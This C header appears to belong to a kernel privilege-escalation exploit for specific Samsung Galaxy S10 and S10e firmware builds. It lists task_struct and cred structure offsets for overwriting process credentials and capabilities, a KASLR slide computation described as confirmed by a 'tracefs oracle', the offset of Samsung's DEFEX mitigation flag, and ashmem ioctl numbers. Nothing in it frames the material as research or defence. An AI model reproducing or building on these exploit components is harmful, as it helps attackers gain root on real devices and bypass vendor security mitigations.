#ifndef S10_KOFFSETS_H
#define S10_KOFFSETS_H
#include <stdint.h>
#include "offsets_s10_g973u1ueu9ixe1.h"
#include "offsets_s10_g973u1ueu9ixj1.h"
#include "offsets_s10_g973usqu9ixe2.h"
#include "offsets_s10e_g970usqu9ixe2.h"

/*
 * Derived / runtime-computed addresses.
 * The kernel KASLR slide is 32KB aligned (0..0x1f8000) and the tracefs
 * oracle confirms it. Target-specific kernel symbols live in target.c.
 */
static inline uint64_t kaddr(uint64_t link_addr, uint64_t slide) {
    return link_addr + slide;
}

/*
 * Samsung 4.14.190 task_struct layout. The S10 (SM-G973U1 IXE1/IXJ1,
 * SM-G973U) and S10e kernel configs differ only in device drivers, so the
 * core struct layout is shared. Offsets verified against the S10/S10e
 * vmlinux disassembly.
 */
#define TASK_REAL_CRED_OFF      UINT64_C(0x850)  /* commit_creds: [current+0x850] */
#define TASK_CRED_OFF           UINT64_C(0x858)  /* commit_creds: [current+0x858] */
#define TASK_COMM_OFF           UINT64_C(0x860)  /* __set_task_comm strlcpy destination */
#define TASK_MM_OFF             UINT64_C(0x5f8)  /* get_task_mm: [task+0x5f8] */
#define TASK_TASKS_OFF          UINT64_C(0x5a8)  /* try_to_freeze_tasks: [task+0x5a8] */
#define TASK_GROUP_LEADER_OFF   UINT64_C(0x6e8)  /* __task_pid_nr_ns: [task+0x6e8] */
#define TASK_PID_LINKS_OFF      UINT64_C(0x720)  /* __task_pid_nr_ns / find_task_by_vpid */
#define TASK_PI_BLOCKED_ON_OFF  UINT64_C(0x948)  /* rt_mutex_adjust_pi / remove_waiter */
#define TASK_SIGNAL_OFF         UINT64_C(0x890)  /* do_exit / exit_signals / walk_process_tree */
#define TASK_SIGNAL_THREAD_HEAD_OFF UINT64_C(0x10)
#define TASK_THREAD_NODE_OFF    UINT64_C(0x768)  /* try_to_freeze_tasks: entry - 0x768 */
#define TASK_DEFEX_FLAG_OFF     UINT64_C(0x6a8)  /* task_defex_enforce: [task+0x6a8]; closed defex_patch_comm used tasks+0x100 */

/* cred */
#define CRED_UID_OFF            0x04
#define CRED_GID_OFF            0x08
#define CRED_SUID_OFF           0x0c
#define CRED_SGID_OFF           0x10
#define CRED_EUID_OFF           0x14
#define CRED_EGID_OFF           0x18
#define CRED_FSUID_OFF          0x1c
#define CRED_FSGID_OFF          0x20
#define CRED_SECUREBITS_OFF     0x24
#define CRED_CAP_INH_OFF        0x28
#define CRED_CAP_PERM_OFF       0x30
#define CRED_CAP_EFF_OFF        0x38
#define CRED_CAP_BSET_OFF       0x40
#define CRED_CAP_AMB_OFF        0x48

/* ashmem ioctl numbers (arm64) */
#define ASHMEM_SET_NAME         0x41007701u
#define ASHMEM_GET_NAME         0x81007702u
#define ASHMEM_SET_SIZE         0x40087703u
#define ASHMEM_GET_SIZE         0x00007704u

#endif
